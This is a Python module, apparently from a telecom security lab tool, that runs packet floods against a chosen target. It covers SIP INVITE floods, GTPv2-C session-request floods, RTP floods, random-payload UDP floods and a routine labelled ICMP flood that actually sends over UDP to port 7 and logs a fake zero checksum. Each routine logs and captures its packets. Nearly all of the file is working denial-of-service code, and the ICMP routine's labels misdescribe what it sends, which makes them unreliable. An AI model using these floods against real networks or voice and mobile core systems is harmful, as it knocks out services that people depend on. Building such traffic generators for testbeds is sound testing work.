import time
import socket
import struct
import random
from orchestrator.logger import log
from orchestrator.metrics import increment_packets
from orchestrator.capture import capture

def run_attack(data: dict):
    target      = data.get("target", "127.0.0.1")
    attack_type = data.get("attack", "sip_flood")
    count       = data.get("count", 100)

    log("WARNING", "Attack", f"Running {attack_type} → {target} ({count} packets)")

    if attack_type == "sip_flood":
        _sip_flood(target, count)
    elif attack_type == "gtp_flood":
        _gtp_flood(target, count)
    elif attack_type == "rtp_flood":
        _rtp_flood(target, count)
    elif attack_type == "icmp_flood":
        _icmp_flood(target, count)
    elif attack_type == "udp_flood":
        _udp_flood(target, count, data.get("port", 9999))
    else:
        log("ERROR", "Attack", f"Unknown attack type: {attack_type}")
        raise ValueError(f"Unknown attack: {attack_type}")

    log("WARNING", "Attack", f"{attack_type} completed ({count} packets sent)")


def _sip_flood(target: str, count: int):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        for i in range(count):
            msg = (
                f"INVITE sip:victim@{target} SIP/2.0\r\n"
                f"Via: SIP/2.0/UDP 127.0.0.1:5060;branch=z9hG4bK{i:06d}\r\n"
                f"From: <sip:flood{i}@127.0.0.1>;tag={i}\r\n"
                f"To: <sip:victim@{target}>\r\n"
                f"Call-ID: flood-{i}@127.0.0.1\r\n"
                f"CSeq: 1 INVITE\r\nContent-Length: 0\r\n\r\n"
            ).encode()
            sock.sendto(msg, (target, 5060))
            increment_packets()
            capture("SIP", target, 5060, msg, {
                "method":   "INVITE (flood)",
                "call_id":  f"flood-{i}@127.0.0.1",
                "from":     f"flood{i}@127.0.0.1",
                "to":       f"victim@{target}",
                "branch":   f"z9hG4bK{i:06d}",
                "cseq":     "1 INVITE",
            })
            if i % 100 == 0:
                log("DEBUG", "Attack", f"SIP flood: {i}/{count}")
    finally:
        sock.close()


def _gtp_flood(target: str, count: int):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        for i in range(count):
            teid   = i & 0xFFFFFFFF
            header = struct.pack(">BBHII", 0x48, 32, 4, teid, i)
            sock.sendto(header, (target, 2123))
            increment_packets()
            capture("GTP-C", target, 2123, header, {
                "msg_type": "Create Session Request (32) [flood]",
                "version":  "GTPv2",
                "teid":     f"0x{teid:08X}",
                "seq_num":  i,
            })
            if i % 100 == 0:
                log("DEBUG", "Attack", f"GTP flood: {i}/{count}")
    finally:
        sock.close()


def _rtp_flood(target: str, count: int):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        for i in range(count):
            header  = struct.pack(">BBHII", 0x80, 0x00, i & 0xFFFF, i * 160, 0x12345678)
            payload = bytes(random.randint(0, 255) for _ in range(160))
            pkt = header + payload
            sock.sendto(pkt, (target, 5004))
            increment_packets()
            capture("RTP", target, 5004, pkt, {
                "version":      2,
                "payload_type": "PCMU/8000 (0) [flood]",
                "seq":          i & 0xFFFF,
                "timestamp":    i * 160,
                "ssrc":         "0x12345678",
                "payload_size": 160,
            })
            if i % 100 == 0:
                log("DEBUG", "Attack", f"RTP flood: {i}/{count}")
    finally:
        sock.close()


def _icmp_flood(target: str, count: int):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    pkt = b"\x08\x00" + bytes(6)
    try:
        for i in range(count):
            sock.sendto(pkt, (target, 7))
            increment_packets()
            capture("ICMP", target, 0, pkt, {
                "type":     "8 (Echo Request)",
                "code":     "0",
                "checksum": "0x0000",
                "seq":      i,
            })
            if i % 100 == 0:
                log("DEBUG", "Attack", f"ICMP flood: {i}/{count}")
    finally:
        sock.close()


def _udp_flood(target: str, count: int, port: int = 9999):
    sock    = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = bytes(random.randint(0, 255) for _ in range(256))
    try:
        for i in range(count):
            sock.sendto(payload, (target, port))
            increment_packets()
            capture("UDP", target, port, payload, {
                "dst_ip":       target,
                "dst_port":     port,
                "payload_size": 256,
                "note":         "UDP flood payload",
            })
            if i % 100 == 0:
                log("DEBUG", "Attack", f"UDP flood: {i}/{count}")
    finally:
        sock.close()
